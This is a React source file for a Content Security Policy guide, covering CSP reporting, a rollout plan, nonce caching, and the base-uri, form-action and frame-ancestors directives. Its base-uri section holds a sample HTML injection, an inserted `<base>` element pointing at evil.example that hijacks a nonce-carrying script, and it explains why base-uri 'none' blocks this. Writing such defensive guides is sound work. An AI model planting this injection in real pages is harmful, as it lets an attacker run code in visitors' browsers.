import { wrapPolicy } from "../csp/highlight";
import { Code } from "../components/Code";
import { Note } from "../components/Note";
import { PolicyCode } from "../components/PolicyCode";
import { PolicyText } from "../components/PolicyText";
import { Section, SectionRef } from "../components/Section";
import { SUBSECTION_ANCHORS } from "../sections";
import { REPORTING_SPEC, SPEC } from "./links";
import { checkPage } from "../csp/page";
import { SAMPLE_LENGTH } from "../csp/report";
import { parsePolicy } from "../csp/policy";
import { NONCE, PAGE_URL, RESOURCES, STRICT_SERIALIZED_POLICY } from "../csp/sample";

const REPORT_POLICY = `script-src 'nonce-${NONCE}' 'strict-dynamic' 'report-sample'; object-src 'none'; base-uri 'none'; report-to csp`;

function exampleReport(): string {
  const policy = parsePolicy(REPORT_POLICY);
  const resource = RESOURCES.find((r) => r.id === "xss-inline")!;
  const ctx = { pageUrl: PAGE_URL, delivery: "header", disposition: "report" } as const;
  const [{ report }] = checkPage([resource], policy, ctx);
  if (!report?.sent) throw new Error("The reporting example must produce a report.");
  return JSON.stringify(report.request.body, null, 2);
}

const EXAMPLE_REPORT = exampleReport();

const LISTENER = `document.addEventListener("securitypolicyviolation", (e) => {
  console.log(e.effectiveDirective, e.blockedURI, e.disposition, e.sample);
});`;

export function ReportingSection() {
  return (
    <Section id="reporting">
      <p>
        <code>Content-Security-Policy-Report-Only</code> takes the same syntax and blocks nothing.
        The browser checks every action against it and reports what it would have blocked. Use it to
        see what a policy would break before you enforce it. It only works as a header, not in{" "}
        <code>&lt;meta&gt;</code>.
      </p>
      <p>
        You can send both headers at once. The browser enforces one policy and monitors the other,
        so a site can keep its current policy while testing a stricter one.
      </p>

      <h3>Where reports go</h3>
      <p>
        <code>report-to</code> names an endpoint defined in the <code>Reporting-Endpoints</code>{" "}
        header (<a href={REPORTING_SPEC}>Reporting API</a>):
      </p>
      <Code>
        Reporting-Endpoints: csp=&quot;https://shop.example/csp-reports&quot;
        {"\n"}
        Content-Security-Policy-Report-Only:{" "}
        <PolicyText serializedPolicy={wrapPolicy(REPORT_POLICY, "  ")} />
      </Code>
      <p>
        The browser batches reports and POSTs them as <code>application/reports+json</code>. This is
        what the injected inline script from the playground produces under that policy:
      </p>
      <Code>{EXAMPLE_REPORT}</Code>
      <ul>
        <li>
          <code>blockedURL</code> is a URL for fetches, <code>&quot;inline&quot;</code> for inline
          code and <code>&quot;eval&quot;</code> for <code>eval</code>. A URL whose scheme is not{" "}
          <code>http</code> or <code>https</code> is reported as just the scheme: a blocked{" "}
          <code>data:</code> image reports <code>&quot;data&quot;</code>.
        </li>
        <li>
          <code>sample</code> holds the first {SAMPLE_LENGTH} characters of inline code, only when
          the list has <code>&apos;report-sample&apos;</code>. It can contain user data; treat it as
          such.
        </li>
        <li>
          <code>report-to</code> is supported in Chrome 70, Safari 16.4 and Firefox 149.
        </li>
      </ul>
      <p>
        The older <code>report-uri https://…</code> sends one <code>application/csp-report</code>{" "}
        POST per violation to each URL it lists, with a body under a{" "}
        <code>&quot;csp-report&quot;</code> key and hyphenated names (<code>blocked-uri</code>,{" "}
        <code>effective-directive</code>). It is deprecated and ignored when <code>report-to</code>{" "}
        is present, so sending both covers old and new browsers (
        <a href={`${SPEC}#directive-report-uri`}>§ 6.5.1</a>). To see this format, replace{" "}
        <code>report-to csp</code> with <code>report-uri /csp-reports</code> in the playground
        policy and open a blocked row.
      </p>
      <p>
        In the page itself, every violation fires a <code>securitypolicyviolation</code> event,
        useful in end-to-end tests:
      </p>
      <Code>{LISTENER}</Code>
      <Note label="Noise">
        Browser extensions inject scripts and styles into pages, and those show up in reports. Their
        URLs have schemes like <code>chrome-extension</code> and <code>moz-extension</code>, so{" "}
        <code>blockedURL</code> holds just that scheme; filter on it. Expect reports from old
        browsers, bots and translation tools as well. Rate-limit the collector: it is a public
        endpoint.
      </Note>
    </Section>
  );
}

const OLD_ENFORCED_POLICY = "script-src 'self' 'unsafe-inline' https://cdn.jsdelivr.net";
const NEW_REPORT_ONLY_POLICY = `${STRICT_SERIALIZED_POLICY}; report-to csp`;

export function RolloutSection() {
  return (
    <Section id="rollout">
      <p>
        Writing the header is the easy part of a rollout. Most of the work is changing the HTML and
        scripts so that they run under a strict policy.
      </p>
      <ol className="steps">
        <li>
          <strong>Ship a strict policy in report-only mode.</strong> Use the nonce-based policy from{" "}
          <SectionRef id="script-src" anchor={SUBSECTION_ANCHORS.strictDynamic} /> with{" "}
          <code>report-to</code>. The reports show what needs to change.
        </li>
        <li>
          <strong>Add nonces where the server renders scripts.</strong> Every{" "}
          <code>&lt;script&gt;</code> in your templates gets <code>nonce=&quot;…&quot;</code>.
          Static pages use hashes instead.
        </li>
        <li>
          <strong>Remove inline event handlers and javascript: URLs.</strong> Replace{" "}
          <code>onclick</code> attributes with <code>addEventListener</code>, and{" "}
          <code>href=&quot;javascript:…&quot;</code> with buttons.
        </li>
        <li>
          <strong>Deal with eval.</strong> Find which library needs{" "}
          <code>&apos;unsafe-eval&apos;</code> (template compilers, some JSON polyfills, old bundler
          dev modes) and replace it or accept the risk knowingly.
        </li>
        <li>
          <strong>Check third parties.</strong> Scripts that use <code>document.write</code> to add
          scripts break under <code>&apos;strict-dynamic&apos;</code>, because those scripts are
          parser-inserted.
        </li>
        <li>
          <strong>Enforce, and keep reporting.</strong> Move the policy to{" "}
          <code>Content-Security-Policy</code> with its <code>report-to</code>. Check each new
          violation: it can be a regression, a changed third-party script, a browser extension or an
          attack.
        </li>
        <li>
          <strong>Then tighten the rest.</strong> <code>object-src &apos;none&apos;</code>,{" "}
          <code>base-uri &apos;none&apos;</code> and <code>frame-ancestors</code> are cheap. A full{" "}
          <code>default-src &apos;none&apos;</code> allowlist for images, styles and connections is
          more work and mostly limits data exfiltration, not script execution.
        </li>
      </ol>
      <p>While migrating, the old policy can stay enforced next to the new one in report-only:</p>
      <Code>
        Content-Security-Policy: <PolicyText serializedPolicy={OLD_ENFORCED_POLICY} />
        {"\n"}Content-Security-Policy-Report-Only:{" "}
        <PolicyText serializedPolicy={NEW_REPORT_ONLY_POLICY} />
      </Code>
      <h3>Nonces and caching</h3>
      <p>
        A nonce must be unique per response. If a CDN, reverse proxy or service worker caches the
        HTML, every visitor gets the same nonce, and an attacker can read it from their own copy and
        put it in an injected script. Either keep HTML with nonces out of shared caches (
        <code>Cache-Control: no-store</code>, or <code>private</code> if only the browser caches
        it), have the CDN or proxy replace the nonce on each response, or use hashes for pages that
        must be cached.
      </p>
    </Section>
  );
}

const FRAME = `frame-ancestors 'self' https://partner.example`;
const BASE_ATTACK = `<!-- injected above the page's own scripts -->
<base href="https://evil.example/">
...
<!-- the server's script, with a valid nonce -->
<script nonce="${NONCE}" src="/static/app.4f1c.js"></script>
<!-- now loads https://evil.example/static/app.4f1c.js -->`;

export function NavigationSection() {
  return (
    <Section id="navigation">
      <p>
        <code>frame-ancestors</code>, <code>base-uri</code> and <code>form-action</code> are not
        fetch directives. They have no fallback, so <code>default-src</code> never covers them:
        leave one out and it is unrestricted. <code>object-src</code>, at the end of this section,
        is a fetch directive.
      </p>

      <h3>frame-ancestors</h3>
      <p>
        Controls which pages can embed this one in a frame, which protects against clickjacking. It
        checks every ancestor, not just the parent. <code>&apos;none&apos;</code> is roughly{" "}
        <code>X-Frame-Options: DENY</code>, <code>&apos;self&apos;</code> roughly{" "}
        <code>SAMEORIGIN</code>, and unlike <code>X-Frame-Options</code> it takes a list of hosts.
        An enforced <code>frame-ancestors</code> overrides <code>X-Frame-Options</code> (
        <a href={`${SPEC}#frame-ancestors-and-frame-options`}>§ 6.4.2.2</a>).
      </p>
      <PolicyCode header="Content-Security-Policy" serializedPolicy={FRAME} />
      <p>
        Browsers must ignore it in a <code>&lt;meta&gt;</code> policy, so send it as a header.
      </p>

      <h3>base-uri</h3>
      <p>
        An injected <code>&lt;base&gt;</code> element changes where every relative URL on the page
        points, including the <code>src</code> of scripts that carry a valid nonce:
      </p>
      <Code>{BASE_ATTACK}</Code>
      <p>
        That is why strict policies always include <code>base-uri &apos;none&apos;</code> (or{" "}
        <code>&apos;self&apos;</code> if you use a <code>&lt;base&gt;</code> element).
      </p>

      <h3>form-action</h3>
      <p>
        Restricts where forms can submit. An injected <code>&lt;form&gt;</code>, or an injected{" "}
        <code>formaction</code> attribute on a button inside your real form, can post a password to
        the attacker. <code>form-action &apos;self&apos;</code> stops that; nothing else in the
        policy does.
      </p>

      <h3>object-src</h3>
      <p>
        <code>object-src</code> is a fetch directive and falls back to <code>default-src</code>.
        Strict policies set <code>object-src &apos;none&apos;</code> explicitly because they often
        have no <code>default-src</code>, and <code>&lt;object&gt;</code> and{" "}
        <code>&lt;embed&gt;</code> would otherwise be unrestricted.
      </p>
    </Section>
  );
}
